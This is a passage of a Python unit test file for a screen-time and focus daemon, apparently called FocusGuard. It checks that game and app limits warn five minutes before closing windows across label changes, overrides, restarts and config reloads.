            self.assertEqual(self.daemon.active_category, "Chill > Gaming")
            self.daemon._evaluate_limits()
            note.assert_called_once()
            close.assert_not_called()
            # A limit of the user's on this very app is not hidden by that one.
            # The window was open before it, so it closes after five minutes.
            self.daemon.config["limits"].append({**self.daemon.config["limits"][0], "id": "a", "matchType": "app", "pattern": "^zxqv"})
            self.daemon._evaluate_limits()
            close.assert_not_called()
            self.assertIn("closes in 5 min", note.call_args[0][1])
            self.daemon._evaluate_limits(time.time() + 301)
            close.assert_called_once()
            # Saying it is a game keeps it under the limit for games.
            self.daemon._handle_command({"cmd": "override", "group": "playing"})
            self.assertEqual(self.daemon.active_category, "Chill > Gaming")
            # Clearing history clears what was stored about apps, not what is true.
            self.daemon.store.clear_history("all")
            self.daemon._refresh_classification()
            self.assertTrue(self.daemon.ml_model.known_game("zxqv.exe"))

    def test_a_guessed_activity_never_closes_a_window(self) -> None:
        self.daemon.config["limits"] = [
            {"id": "g", "name": "Games", "enabled": True, "matchType": "group", "pattern": "playing",
             "mode": "block", "dailyMinutes": 0, "usePlayBank": False, "schedule": None, "action": "close"}
        ]
        with mock.patch.object(self.mod, "_close_window", return_value=True) as close, mock.patch.object(
            self.mod, "_send_notification"
        ):
            self.show("brave-browser", "Zelda boss fight - YouTube - Brave")
            self.assertEqual(self.daemon.active_activity, "playing")
            self.daemon._evaluate_limits()
            close.assert_not_called()
            self.daemon.config["categories"].append({"name": "Chill > Fun", "group": "play", "appRegex": "^funapp$"})
            self.daemon.classifier = Classifier(self.daemon.config["categories"])
            self.show("funapp", "Zelda boss fight")
            self.assertEqual(self.daemon.active_activity, "playing")
            self.daemon._evaluate_limits()
            close.assert_not_called()
            # A label that only says Chill does not make it a game either.
            self.daemon.config["limits"][0].update(matchType="category", pattern="^Chill > Gaming$")
            self.daemon.ml_model.learn_app("zxqv.exe", "playing")
            self.daemon.ml_model.train_example("zxqv.exe", "Zxqv", "play")
            self.show("zxqv.exe", "Zxqv")
            self.assertEqual(self.daemon.active_category, "Chill > Gaming")
            self.daemon._evaluate_limits()
            close.assert_not_called()
            self.daemon._handle_command({"cmd": "override", "group": "playing"})
            close.assert_called_once()

    def test_a_reminder_does_not_hide_a_limit_that_closes(self) -> None:
        now = time.time()
        self.daemon.store.record_span(now - 120, now - 1, "zxqv.exe", "Zxqv", "Uncategorized", "neutral", False)
        self.daemon.ml_model.learn_app("zxqv.exe", "playing")
        rule = {"name": "x", "enabled": True, "usePlayBank": False, "schedule": None, "action": "close"}
        self.daemon.config["limits"] = [
            {**rule, "id": "g", "matchType": "category", "pattern": "^Chill > Gaming$", "mode": "block", "dailyMinutes": 0},
            {**rule, "id": "a", "matchType": "app", "pattern": "^zxqv", "mode": "timer", "dailyMinutes": 1},
        ]
        with mock.patch.object(self.mod, "_close_window", return_value=True) as close, mock.patch.object(
            self.mod, "_send_notification"
        ):
            self.show("zxqv.exe", "Zxqv")
            self.daemon.close_from["a"] = (now, now)  # already warned
            self.daemon._evaluate_limits(now)
            close.assert_called_once()

    def test_a_limit_reached_all_at_once_leaves_time_to_save(self) -> None:
        noon = dt.datetime.now().replace(hour=12, minute=0, second=0, microsecond=0).timestamp()
        store = self.daemon.store
        store.record_span(noon - 3600, noon - 1, "zxqv", "Zxqv", "Uncategorized", "neutral", False)
        self.daemon.config["limits"] = [
            {"id": "g", "name": "Games", "enabled": True, "matchType": "category", "pattern": "^Chill > Gaming$",
             "mode": "timer", "dailyMinutes": 45, "usePlayBank": False, "schedule": None, "action": "close"}
        ]
        self.daemon.config["categories"].append({"name": "Chill > Gaming", "group": "play", "priority": 90, "appRegex": "^zxqv$"})
        self.daemon.classifier = Classifier(self.daemon.config["categories"])
        self.daemon.span_start_ts = noon
        with mock.patch.object(self.mod, "_close_window", return_value=True) as close, mock.patch.object(
            self.mod, "_send_notification"
        ) as note, mock.patch.object(self.mod, "_play_sound"):
            self.show("zxqv", "Zxqv")
            self.daemon._evaluate_limits(noon)
            self.assertEqual(self.daemon.last_alert["level"], "none")

            store.rescore_uncertain(self.daemon.classifier, self.daemon.ml_model, {}, 0.0)  # a label moved an hour
            self.assertAlmostEqual(self.daemon._evaluate_limits(noon + 1), 300.0)
            self.assertIn("closes in 5 min", note.call_args[0][1])
            self.assertEqual((self.daemon.last_alert["level"], self.daemon.last_alert["remainingSec"]), ("warn", 300))
            self.daemon._evaluate_limits(noon + 200)
            note.assert_called_once()
            close.assert_not_called()

            # A restart does not start the wait again.
            self.daemon._keep_timers()
            self.daemon.coach.extra = json.loads(json.dumps(self.daemon.coach.extra))
            self.daemon.close_from = {}
            self.daemon._restore_timers(noon + 250)
            self.daemon._evaluate_limits(noon + 301)
            close.assert_called_once()
            # Undone and done again: that is a new surprise.
            before = store.conn.execute("SELECT id, category, group_name FROM spans").fetchall()
            store.conn.execute("UPDATE spans SET category = 'Uncategorized', group_name = 'neutral'")
            self.daemon.span_start_ts = noon + 400
            self.daemon._evaluate_limits(noon + 400)
            self.assertEqual(self.daemon.last_alert["level"], "none")
            for row in before:
                store.conn.execute("UPDATE spans SET category = ?, group_name = ? WHERE id = ?", (row[1], row[2], row[0]))
            self.daemon.limits_moved = True  # as after a reload
            self.daemon._evaluate_limits(noon + 700)
            close.assert_called_once()
            # The next day has its own warning.
            self.assertGreater(self.daemon._may_close_from("g", noon + 90_000, 300.0), noon + 90_000)

    @contextlib.contextmanager
    def limits_at(self, *limits, **config):
        """A clock, closing limits, and an hour of an app nobody labelled."""
        noon = dt.datetime.now().replace(hour=12, minute=0, second=0, microsecond=0).timestamp()
        self.daemon.store.record_span(noon - 3600, noon - 1, "zxqv", "Zxqv", "Uncategorized", "neutral", False)
        base = {"enabled": True, "matchType": "group", "pattern": "playing", "mode": "timer",
                "dailyMinutes": 45, "usePlayBank": False, "schedule": None, "action": "close"}
        self.daemon.config.update({"limits": [{**base, **limit} for limit in limits], **config})
        clock = mock.Mock(return_value=noon)
        with mock.patch.object(self.mod, "_close_window", return_value=True) as close, mock.patch.object(
            self.mod, "_send_notification"
        ) as note, mock.patch.object(self.mod, "_play_sound"), mock.patch.object(self.mod.time, "time", clock):
            self.daemon.span_start_ts = noon

            def at(second, command=None, look=True):
                clock.return_value = noon + second
                if not look:
                    pass
                elif command:
                    self.daemon._handle_command(command)
                else:
                    self.daemon._evaluate_limits(noon + second)
                return close.call_count

            yield at, note

    PLAYING, AUTO = {"cmd": "override", "group": "playing"}, {"cmd": "override", "group": "auto"}

    def go(self, second_at, second, app, title) -> int:
        """Bring another window to the front."""
        second_at(second, look=False)
        self.daemon._flush_span(self.mod.time.time())
        self.show(app, title)
        self.daemon.active_address = app
        self.daemon._refresh_classification()
        return second_at(second)

    def test_label_undo_label_warns_again(self) -> None:
        with self.limits_at({"id": "g", "name": "Games"}) as (at, note):
            self.show("zxqv", "Zxqv")
            at(0)
            self.assertEqual(at(10, self.PLAYING), 0)
            self.assertIn("closes in 5 min", note.call_args[0][1])
            at(20, self.AUTO)
            self.assertEqual(self.daemon.last_alert["level"], "none")
            told = note.call_count
            self.assertEqual(at(200, self.PLAYING), 0)
            self.assertEqual(note.call_count, told + 1)
            at(210, self.AUTO)
            self.assertEqual(at(3600, self.PLAYING), 0)
            self.assertEqual(at(3899), 0)
            self.assertEqual(at(3901), 1)

    def test_a_label_after_an_ordinary_warning_is_a_new_surprise(self) -> None:
        with self.limits_at({"id": "g", "name": "Games", "dailyMinutes": 6}) as (at, _note):
            self.show("steam", "Steam")
            at(0, self.PLAYING)
            at(61)  # five minutes left
            self.assertEqual(self.daemon.last_alert["level"], "warn")
            self.go(at, 80, "zxqv", "Zxqv")
            at(3600)
            self.assertEqual(at(3610, self.PLAYING), 0)
            self.assertEqual(at(3909), 0)
            self.assertEqual(at(3911), 1)

    def test_a_label_that_leaves_seconds_still_leaves_five_minutes(self) -> None:
        with self.limits_at({"id": "g", "name": "Games", "dailyMinutes": 3608 / 60}) as (at, note):
            self.show("zxqv", "Zxqv")
            at(0)
            at(1, self.PLAYING)
            self.assertEqual(self.daemon.last_alert["level"], "warn")
            self.assertEqual(at(20), 0)
            self.assertIn("closes in 5 min", note.call_args[0][1])
            self.assertEqual(at(302), 1)

    def test_a_limit_hidden_by_another_is_still_followed(self) -> None:
        with self.limits_at({"id": "a", "name": "A"}, {"id": "b", "name": "B", "action": "notify"}) as (at, _note):
            self.show("zxqv", "Zxqv")
            at(0)
            at(1, self.PLAYING)
            self.daemon.config["limits"][0]["dailyMinutes"] = 300
            at(100)
            self.daemon.config["limits"][0]["dailyMinutes"] = 45
            self.daemon.limits_moved = True  # as after a reload
            self.assertEqual(at(2000), 0)
            self.assertEqual(at(2301), 1)

    def test_a_surprise_nobody_saw_is_told_when_the_window_is_in_front(self) -> None:
        with self.limits_at({"id": "a", "name": "A", "matchType": "app", "pattern": "^zxqv$"}) as (at, note):
            self.show("editor", "Notes")
            at(0)
            note.assert_not_called()
            self.assertEqual(self.go(at, 3000, "zxqv", "Zxqv"), 0)
            self.assertIn("closes in 5 min", note.call_args[0][1])
            self.assertEqual(at(3301), 1)
            self.go(at, 3400, "editor", "Notes")
            self.assertEqual(self.go(at, 3500, "zxqv", "Zxqv"), 2, "used up and told: closes at once")

    def test_a_limit_without_an_id_is_enforced(self) -> None:
        with self.limits_at({"name": "A", "matchType": "app", "pattern": "^zxqv$"}) as (at, _note):
            self.show("zxqv", "Zxqv")
            at(0)
            self.go(at, 200, "editor", "Notes")
            self.assertEqual(self.go(at, 400, "zxqv", "Zxqv"), 1)

    def test_earning_a_little_does_not_buy_five_minutes(self) -> None:
        with self.limits_at({"id": "g", "name": "Games", "dailyMinutes": 0, "usePlayBank": True},
                            warningsMinutes=[], playBank=self.BANK) as (at, note):
            self.show("steam", "Steam")
            at(0, self.PLAYING)
            self.assertEqual(at(70), 0)
            self.assertEqual(at(371), 1)
            self.daemon._flush_span(self.mod.time.time())
            self.daemon.store.record_span(self.mod.time.time() - 7200, self.mod.time.time() - 5000, "code", "x", "Focus > Coding", "work", False)
            at(372)
            self.assertEqual(self.daemon.last_alert["level"], "none")
            # Twelve minutes were earned, so when they are used up that is said again.
            self.assertEqual(at(1200), 1)
            self.assertIn("closes in 5 min", note.call_args[0][1])
            self.assertEqual(at(1501), 2)
            # What was used meanwhile is still owed.
            self.daemon.store.record_span(self.mod.time.time() - 9000, self.mod.time.time() - 8900, "code", "x", "Focus > Coding", "work", False)
            self.assertEqual(at(1561), 3)

    def test_a_limit_switched_off_and_on_warns_again(self) -> None:
        with self.limits_at({"id": "a", "name": "A", "matchType": "app", "pattern": "^zxqv$"}) as (at, _note), mock.patch.object(
            self.mod, "ensure_config", side_effect=lambda *_a: self.daemon.config
        ):
            self.show("zxqv", "Zxqv")
            at(0)
            at(100, {"cmd": "toggle_rule", "ruleId": "a", "enabled": False})
            self.assertEqual(at(2000, {"cmd": "toggle_rule", "ruleId": "a", "enabled": True}), 0)
            self.assertEqual(at(2301), 1)

    BANK = {"enabled": True, "mode": "ratio", "dailyBasePlayMinutes": 1, "earnMinutesPerWorkHour": 20, "dailyMaxPlayMinutes": 120}

    def test_time_the_daemon_moves_itself_is_no_surprise(self) -> None:
        with self.limits_at({"id": "g", "name": "Games", "dailyMinutes": 0, "usePlayBank": True}, playBank=self.BANK) as (at, _note):
            self.show("steam", "Steam")
            at(0, self.PLAYING)
            self.assertEqual(at(70), 1)
            store, noon = self.daemon.store, self.mod.time.time() - 70
            store.record_span(noon - 9000, noon - 8000, "code", "x", "Focus > Coding", "work", False)
            self.assertEqual(at(80), 1)
            # Going away dates back: work goes, and the bank time it earned with it.
            store.conn.execute("DELETE FROM spans WHERE app = 'code'")
            self.assertEqual(at(410), 2)

    def test_a_label_the_dashboard_wrote_is_seen_before_it_says_so(self) -> None:
        with self.limits_at({"id": "g", "name": "Games", "dailyMinutes": 1, "matchType": "category", "pattern": "^Chill > Gaming$"}) as (at, _note):
            self.daemon.config["categories"].append({"name": "Chill > Gaming", "group": "play", "priority": 90, "appRegex": "^steam$"})
            self.daemon.classifier = Classifier(self.daemon.config["categories"])
            self.show("steam", "Steam")
            at(0)
            self.assertEqual(at(301), 1)
            self.go(at, 302, "editor", "Notes")
            with contextlib.closing(sqlite3.connect(self.daemon.store.db_path)) as other:
                other.execute("UPDATE spans SET category = 'Chill > Gaming', group_name = 'play' WHERE app = 'zxqv'")
                other.commit()
            at(303)
            self.assertEqual(self.go(at, 3000, "steam", "Steam"), 1)
            self.assertEqual(at(3301), 2)

    def test_a_label_that_lets_a_limit_close_warns_first(self) -> None:
        with self.limits_at({"id": "g", "name": "Games", "dailyMinutes": 1, "matchType": "category", "pattern": "^Chill > Gaming$"}) as (at, note), \
                mock.patch.object(self.mod, "is_game_process", side_effect=lambda app, _pid: app == "found.exe"):
            self.daemon.config["categories"].append({"name": "Chill > Gaming", "group": "play", "priority": 90, "appRegex": "^steam$"})
            self.daemon.classifier = Classifier(self.daemon.config["categories"])
            self.show("steam", "Steam")
            at(0)
            self.assertEqual(at(301), 1)
            self.assertEqual(self.go(at, 302, "found.exe", "Found"), 1, "only reminded about")
            at(400)
            self.assertEqual(at(500, self.PLAYING), 1)
            self.assertIn("closes in 5 min", note.call_args[0][1])
            self.assertEqual(at(799), 1)
            self.assertEqual(at(801), 2)

    def test_a_rule_saved_by_the_dashboard_warns_first(self) -> None:
        with self.limits_at({"id": "g", "name": "Games", "dailyMinutes": 1, "matchType": "category", "pattern": "^Chill > Gaming$"}) as (at, _note):
            gaming = {"name": "Chill > Gaming", "group": "play", "priority": 90, "appRegex": "^steam$"}
            self.daemon.config["categories"].append(gaming)
            self.daemon.classifier = Classifier(self.daemon.config["categories"])
            self.show("steam", "Steam")
            at(0)
            self.assertEqual(at(61), 1)
            self.go(at, 62, "editor", "Notes")
            saved = json.loads(json.dumps(self.daemon.config))
            saved["categories"].append({**gaming, "appRegex": "^zxqv$"})
            with mock.patch.object(self.mod, "ensure_config", return_value=saved), mock.patch.object(
                self.daemon, "_config_readable", return_value=True
            ), mock.patch.object(self.mod, "_query_active_window", return_value=("editor", "Notes", "e", None)):
                at(100, {"cmd": "reload"})
            self.assertEqual(self.go(at, 3000, "zxqv", "Zxqv"), 1)
            self.assertEqual(at(3301), 2)
            with mock.patch.object(self.mod, "ensure_config", return_value=json.loads(json.dumps(saved))):
                at(3400, {"cmd": "reload"})
            self.assertEqual(at(3500), 4, "saving nothing new buys nothing")

    def test_a_button_on_an_empty_desktop_buys_nothing(self) -> None:
        with self.limits_at({"id": "g", "name": "Games", "dailyMinutes": 1, "matchType": "app", "pattern": "^steam$"}) as (at, _note), \
                mock.patch.object(self.mod, "ensure_config", side_effect=lambda *_a: self.daemon.config):
            self.show("steam", "Steam")
            at(0)
            self.assertEqual(at(61), 1)
            self.go(at, 62, "", "")
            at(70, {"cmd": "session", "action": "stop"})
            self.assertEqual(self.go(at, 80, "steam", "Steam"), 2)

    def test_two_limits_with_one_id_both_close(self) -> None:
        rule = {"id": "g", "name": "Games", "matchType": "app", "pattern": "^steam$"}
        with self.limits_at({**rule, "dailyMinutes": 10}, {**rule, "dailyMinutes": 60}) as (at, note):
            self.show("steam", "Steam")
            for second in (0, 300, 540, 599):
                self.assertEqual(at(second), 0)
            self.assertEqual(at(601), 1)
            self.assertLess(note.call_count, 4)

    def test_a_limit_with_a_mistake_in_it_stops_nothing(self) -> None:
        bad = {"matchType": "app", "pattern": "^other$"}
        with self.limits_at(
            {**bad, "id": "a", "schedule": "evenings"}, {**bad, "id": "b", "dailyMinutes": "lots"},
            {**bad, "id": "c", "schedule": {"days": ["Mon"], "start": 9, "end": 17}},
            {"id": "g", "name": "Games", "matchType": "app", "pattern": "^steam$", "dailyMinutes": 10},
        ) as (at, _note):
            self.show("steam", "Steam")
            for second in (0, 300, 540):
                at(second)
            self.assertEqual(at(601), 1)

    def test_a_label_under_a_used_up_limit_warns_first(self) -> None:
        with self.limits_at({"id": "g", "name": "Games", "dailyMinutes": 1}) as (at, _note):
            self.show("steam", "Steam")
            at(0, self.PLAYING)
            at(1)
            self.assertEqual(at(400), 1)
            self.go(at, 401, "newapp", "Unsaved work")
            self.assertEqual(at(402, self.PLAYING), 1)
            self.assertEqual(at(701), 1)
            self.assertEqual(at(703), 2)

    def labels_changed(self, *edits):
        """Change the labels as the Dashboard does: in the file. Returns what the last edit did."""
        self.addCleanup(focusguard_core.use_labels, None)
        config = json.loads(json.dumps(self.daemon.config))
        for edit in edits:
            out = focusguard_core.edit_labels(config, edit)
        focusguard_core.save_config(config, self.daemon.config_path)
        return out

    def test_a_users_label_works_like_any_other(self) -> None:
        with self.limits_at() as (at, note):
            self.show("zxqv", "Zxqv")
            mine = self.labels_changed({"op": "add", "item": {"label": "Chess 🧪", "group": "play"}})
            self.daemon.config = {**self.daemon.config}  # The Dashboard's copy is not the daemon's.
            at(0, {"cmd": "reload"})
            self.assertIn({"id": mine, "group": "play", "label": "Chess 🧪"}, self.sent[-1]["activities"])
            self.assertEqual([a["label"] for a in self.sent[-1]["activities"]].count(None), 10)
            for name in (mine, "chess 🧪"):
                at(1, {"cmd": "override", "group": name})
                active = self.sent[-1]["active"]
                self.assertEqual((active["group"], active["activity"], active["source"]), ("play", mine, "override"))
            at(61, {"cmd": "ping"})
            self.assertEqual(self.sent[-1]["today"]["activities"][mine], 3661)  # The hour before was the same window.
            # A page is learned, and a similar one is guessed.
            self.show("brave-browser", "Sicilian endgame puzzle")
            at(62, {"cmd": "override", "group": mine})
            self.show("brave-browser", "Sicilian endgame study")
            self.assertEqual(self.daemon.active_activity, mine)
            at(63, {"cmd": "app_override", "app": "brave-browser", "group": mine, "minutes": 5})
            self.assertEqual((self.daemon.active_activity, self.daemon.active_group), (mine, "play"))
            self.assertEqual(note.call_count, 0)

    def test_a_limit_on_a_users_label_closes_only_what_the_user_labelled(self) -> None:
        with self.limits_at() as (at, note):
            mine = self.labels_changed({"op": "add", "item": {"label": "Chess", "group": "play"}})
            focusguard_core.use_labels(json.loads(self.daemon.config_path.read_text(encoding="utf-8")))
            self.daemon.config["limits"] = [{"id": "c", "name": "Chess limit", "enabled": True, "matchType": "group", "pattern": mine,
                                             "mode": "timer", "dailyMinutes": 45, "action": "close"}]
            self.show("zxqv", "Zxqv")
            self.assertEqual(at(0, {"cmd": "override", "group": mine}), 0)
            self.assertIn("closes in 5 min", note.call_args[0][1])
            self.assertEqual(at(299), 0)
            self.assertEqual(at(301), 1)
            self.go(at, 400, "brave-browser", "Zxqv")  # Only the model says so.
            self.assertEqual((self.daemon.active_activity, at(1500)), (mine, 1))

    def test_an_unknown_label_is_no_auto(self) -> None:
        self.show("brave-browser", "Zorblax 1 - Brave")
        self.daemon._handle_command({"cmd": "override", "group": "playing"})
        for name in ("my-gone-0001", "nonsense"):
            self.daemon._handle_command({"cmd": "override", "group": name})
            self.assertEqual(self.sent[-1]["event"], "error")
            self.assertEqual(self.daemon.active_reason["source"], "taught", "the label from before stays")
        self.daemon._handle_command({"cmd": "override", "group": None})
        self.assertNotEqual(self.daemon.active_reason["source"], "taught")

    def test_removing_a_label_into_a_closing_limit_warns_first(self) -> None:
        closing = {"id": "g", "name": "Games", "pattern": "playing", "dailyMinutes": 30}
        for told in (False, True):
            with self.subTest(told=told), self.limits_at(closing) as (at, note):
                self.daemon.store.conn.execute("DELETE FROM spans")
                self.daemon.close_from.clear()
                self.daemon.limit_left.clear()
                self.daemon.last_notify_at.clear()
                self.daemon.last_close_at.clear()
                noon = self.mod.time.time()
                self.daemon.store.record_span(noon - 3600, noon - 1, "zxqv", "Zxqv", "C", "play", False, "play", "watching")
                self.show("zxqv", "Zxqv")
                self.daemon.overrides_by_key[self.daemon._window_key()] = "watching"
                self.daemon._refresh_classification()
                if told:  # Used up and heard of earlier today.
                    self.daemon.close_from["g"] = (noon - 3000, noon - 2700)
                self.assertEqual(at(0), 0)
                self.assertEqual(self.daemon.last_alert["level"], "none")
                self.labels_changed({"op": "remove", "key": "watching", "into": "playing"})
                self.assertEqual(at(10, {"cmd": "reload"}), 0)
                self.assertIn("closes in 5 min", note.call_args[0][1])
                self.assertEqual(self.sent[-1]["active"]["activity"], "playing")
                self.assertNotIn("watching", self.sent[-1]["today"]["activities"])
                self.assertEqual(at(309), 0)
                self.assertEqual(at(311), 1)
                # Put back, its time is its own again.
                self.labels_changed({"op": "restore", "key": "watching"})
                at(400, {"cmd": "reload"})
                self.assertEqual((self.daemon.last_alert["level"], self.sent[-1]["active"]["activity"]), ("none", "watching"))
                self.assertEqual(at(2000), 1)

    def restart(self, now) -> None:
        """What a new daemon has: the saved timers and the config, nothing else."""
        saved = json.loads(json.dumps(self.daemon.coach.extra))
        self.daemon.close_from, self.daemon.label_from, self.daemon.last_notify_at, self.daemon.limit_left = {}, {}, {}, {}
        self.daemon.history_version = self.daemon.store.conn.execute("PRAGMA data_version").fetchone()[0]
        self.daemon.limits_moved = False
        self.daemon.coach.extra = saved
        self.daemon.config = ensure_config(self.daemon.config_path)
        self.daemon._restore_timers(now)

    def test_a_restart_does_not_lose_the_new_warning(self) -> None:
        for when in ("before the reload", "after it, switched off", "nothing changed"):
            with self.subTest(when), self.limits_at({"id": "g", "name": "Games", "dailyMinutes": 30}) as (at, note), \
                    mock.patch.object(self.mod, "_query_active_window", return_value=("zxqv", "Zxqv", "aa", None)), \
                    mock.patch.object(self.daemon, "_connect_hyprland"):
                self.daemon.last_close_at.clear()
                self.daemon.brought_by.clear()
                noon = self.mod.time.time()
                self.show("zxqv", "Zxqv")
                at(0, {"cmd": "override", "group": "watching"})
                self.daemon.close_from["g"] = (noon - 3000, noon - 2700)  # Used up and heard of earlier today.
                self.daemon.store.record_span(noon - 9000, noon - 4000, "steam", "x", "C", "play", False, "play", "playing")
                focusguard_core.save_config(self.daemon.config, self.daemon.config_path)
                self.daemon._keep_timers()
                off = when.startswith("after")
                if off:
                    at(4, {"cmd": "power", "on": False})
                if when != "nothing changed":
                    self.labels_changed({"op": "remove", "key": "watching", "into": "playing"})
                if off:
                    at(5, {"cmd": "reload"})
                self.restart(noon + 10)
                if off:
                    at(10, {"cmd": "power", "on": True})
                if when == "nothing changed":
                    self.assertEqual(self.daemon.close_from, {"g": (noon - 3000, noon - 2700)})
                    continue
                self.assertEqual(at(10), 0)
                self.assertIn("closes in 5 min", note.call_args[0][1])
                self.assertEqual(at(309), 0)
                self.assertEqual(at(311), 1)
                self.labels_changed({"op": "restore", "key": "watching"})
                at(400, {"cmd": "reload"})

    def test_a_limit_that_a_removal_nearly_uses_up_still_leaves_five_minutes(self) -> None:
        for when in ("restarted", "out of schedule"):
            with self.subTest(when), self.limits_at({"id": "g", "name": "Games", "dailyMinutes": 10}) as (at, note):
                self.daemon.last_close_at.clear()
                self.daemon.overrides_by_key.clear()
                self.daemon.store.conn.execute("DELETE FROM spans")
                noon = self.mod.time.time()
                self.daemon.store.record_span(noon - 580, noon, "zxqv", "x", "C", "play", False, "play", "watching")
                if when == "out of schedule":
                    self.daemon.config["limits"][0]["schedule"] = {"start": "12:30", "end": "23:59"}
                focusguard_core.save_config(self.daemon.config, self.daemon.config_path)
                self.show("editor", "Notes")
                at(0)
                self.daemon._keep_timers()
                self.labels_changed({"op": "remove", "key": "watching", "into": "playing"})
                if when == "restarted":
                    self.restart(noon + 1)
                else:
                    at(1, {"cmd": "reload"})
                self.go(at, 2000, "zxqv", "Zxqv")
                self.daemon.overrides_by_key[self.daemon._window_key()] = "watching"
                self.daemon._refresh_classification()
                self.assertEqual(at(2001), 0)
                self.assertEqual(self.daemon.last_alert["level"], "warn")
                self.assertGreater(note.call_count, 0)
                self.assertEqual((at(2030), at(2300)), (0, 0))
                self.assertIn("closes in 5 min", note.call_args[0][1])
                self.assertEqual(at(2302), 1)
                self.labels_changed({"op": "restore", "key": "watching"})
                at(2400, {"cmd": "reload"})

    def test_a_block_on_neutral_closes_a_window_with_no_label(self) -> None:
        with self.limits_at({"id": "b", "name": "B", "mode": "block", "pattern": "playing|neutral"}) as (at, _note):
            self.show("zxqv", "Zxqv")
            self.assertEqual((self.daemon.active_activity, at(0)), (None, 1))

    def test_a_block_warns_before_it_closes_what_a_removal_brought_in(self) -> None:
        block = {"id": "b", "name": "No games", "mode": "block"}
        with self.limits_at(block) as (at, note):
            self.show("steam", "Steam")
            self.assertEqual(at(0, self.PLAYING), 1, "a block closes at once")
            self.go(at, 10, "zxqv", "Zxqv")
            self.assertEqual(at(11, {"cmd": "override", "group": "watching"}), 1)
            self.labels_changed({"op": "rename", "key": "coding", "label": "Dev"})
            at(20, {"cmd": "reload"})
            self.go(at, 30, "steam", "Steam")
            self.assertEqual(at(31, self.PLAYING), 2, "another name brings nothing in")
            self.go(at, 40, "zxqv", "Zxqv")
            self.labels_changed({"op": "remove", "key": "watching", "into": "browsing"}, {"op": "remove", "key": "browsing", "into": "playing"})
            self.assertEqual(at(50, {"cmd": "session", "action": "stop"}), 2)
            self.assertIn("is blocked now. This window closes in 5 min", note.call_args[0][1])
            self.assertEqual((self.daemon.last_alert["level"], self.daemon.last_alert["remainingSec"]), ("warn", 300))
            self.assertAlmostEqual(self.daemon._evaluate_limits(self.mod.time.time()), 300.0)
            self.restart(self.mod.time.time())
            self.daemon.active_app, self.daemon.active_title = "zxqv", "Zxqv"
            self.assertEqual(at(349), 2)
            self.assertEqual(at(351), 3)
            self.assertEqual(at(411), 4, "from then on at once again")

    def test_a_block_warns_whoever_else_it_closed_before(self) -> None:
        block = {"id": "b", "name": "No games", "mode": "block", "enabled": False}
        with self.limits_at(block) as (at, note):
            self.show("zxqv", "Zxqv")
            at(0, {"cmd": "override", "group": "watching"})
            # A label made, used, and removed before the daemon reads the config once, with the block off.
            config = json.loads(json.dumps(self.daemon.config))
            self.addCleanup(focusguard_core.use_labels, None)
            mine = focusguard_core.edit_labels(config, {"op": "add", "item": {"label": "Anime", "group": "play"}})
            focusguard_core.edit_labels(config, {"op": "remove", "key": mine, "into": "playing"})
            focusguard_core.save_config(config, self.daemon.config_path)
            at(10, {"cmd": "reload"})
            at(20, {"cmd": "toggle_rule", "ruleId": "b", "enabled": True})
            self.go(at, 30, "steam", "Steam")
            self.assertEqual(at(31, self.PLAYING), 1, "a game was blocked all along")
            self.go(at, 400, "zxqv", "Zxqv")
            self.daemon.overrides_by_key[self.daemon._window_key()] = mine
            self.daemon._refresh_classification()
            self.assertEqual(at(401), 1)
            self.assertIn("closes in 5 min", note.call_args[0][1])
            self.assertEqual((at(700), at(702)), (1, 2))

    def test_an_app_labelled_as_a_whole_warns_too(self) -> None:
        for mode in ("timer", "block"):
            with self.subTest(mode), self.limits_at({"id": "g", "name": "Games", "mode": mode}) as (at, note):
                self.daemon.last_close_at.clear()
                self.daemon.config["categories"] = [{"id": "app-label:zxqv", "app": "zxqv", "name": "Chill > Zxqv", "group": "play",
                                                     "activity": "watching", "appRegex": "^zxqv$"}]
                self.daemon.classifier = Classifier(self.daemon.config["categories"])
                noon = self.mod.time.time()
                self.daemon.store.record_span(noon - 9000, noon - 4000, "zxqv", "x", "Chill > Zxqv", "play", False, activity="watching")
                self.show("zxqv", "Zxqv")
                self.assertEqual((at(0), self.daemon.active_reason["source"], self.daemon.last_alert["level"]), (0, "rule", "none"))
                self.labels_changed({"op": "remove", "key": "watching", "into": "playing"})
                self.assertEqual(at(10, {"cmd": "reload"}), 0)
                self.assertEqual((self.daemon.active_activity, self.sent[-1]["active"]["activity"]), ("watching", "playing"))
                self.assertIn("closes in 5 min", note.call_args[0][1])
                self.assertEqual((at(309), at(311)), (0, 1))
                self.labels_changed({"op": "restore", "key": "watching"})
                at(400, {"cmd": "reload"})
                self.assertEqual((self.sent[-1]["active"]["activity"], self.daemon.last_alert["level"]), ("watching", "none"))

    def test_another_command_may_be_the_first_to_read_a_removal(self) -> None:
        with self.limits_at({"id": "g", "name": "Games", "dailyMinutes": 30}) as (at, note):
            self.show("zxqv", "Zxqv")
            at(0, {"cmd": "override", "group": "watching"})
            self.labels_changed({"op": "remove", "key": "watching", "into": "playing"})
            self.assertEqual(at(10, {"cmd": "set_enforcement", "mode": "enforce"}), 0)
            self.assertIn("closes in 5 min", note.call_args[0][1])
            self.assertEqual(at(309), 0)
            self.assertEqual(at(311), 1)

    def test_games_are_still_found_when_their_label_is_removed(self) -> None:
        self.labels_changed({"op": "remove", "key": "playing", "into": "browsing"})
        self.daemon._handle_command({"cmd": "reload"})
        self.daemon.active_pid = 7
        with mock.patch.object(self.mod, "is_game_process", return_value=True), mock.patch.object(self.daemon.presence, "look") as look:
            self.show("Found.x86_64", "Level 1")
            self.assertEqual((self.daemon.active_activity, self.daemon.active_category), ("playing", "Chill > Gaming"))
            self.daemon._check_presence(time.time())
            self.assertIs(look.call_args[0][3], True, "a game is in front")
            self.daemon._emit_status()
        self.assertEqual(self.sent[-1]["active"]["activity"], "browsing")
        self.assertNotIn("playing", [a["id"] for a in self.sent[-1]["activities"]])

    def test_a_limit_warns_only_at_the_times_in_the_settings(self) -> None:
        with self.limits_at({"id": "g", "name": "Games", "matchType": "app", "pattern": "^steam$", "dailyMinutes": 10}) as (at, note):
            self.show("steam", "Steam")
            for second in range(0, 600, 7):
                self.assertEqual(at(second), 0)
            self.assertEqual([c[0][1] for c in note.call_args_list], ["Games: 5m remaining", "Games: 1m remaining"])
            self.assertEqual(at(601), 1)

    def test_earning_a_little_back_does_not_start_the_warnings_over(self) -> None:
        with self.limits_at({"id": "g", "name": "Games", "matchType": "app", "pattern": "^steam$", "dailyMinutes": 10}) as (at, note):
            self.show("steam", "Steam")
            at(0)
            at(301)
            at(550)
            self.assertEqual(note.call_count, 2)
            limit = self.daemon.config["limits"][0]
            for second, more in ((555, 1), (560, 1.5), (561, 1)):  # as the Chill Bank moves
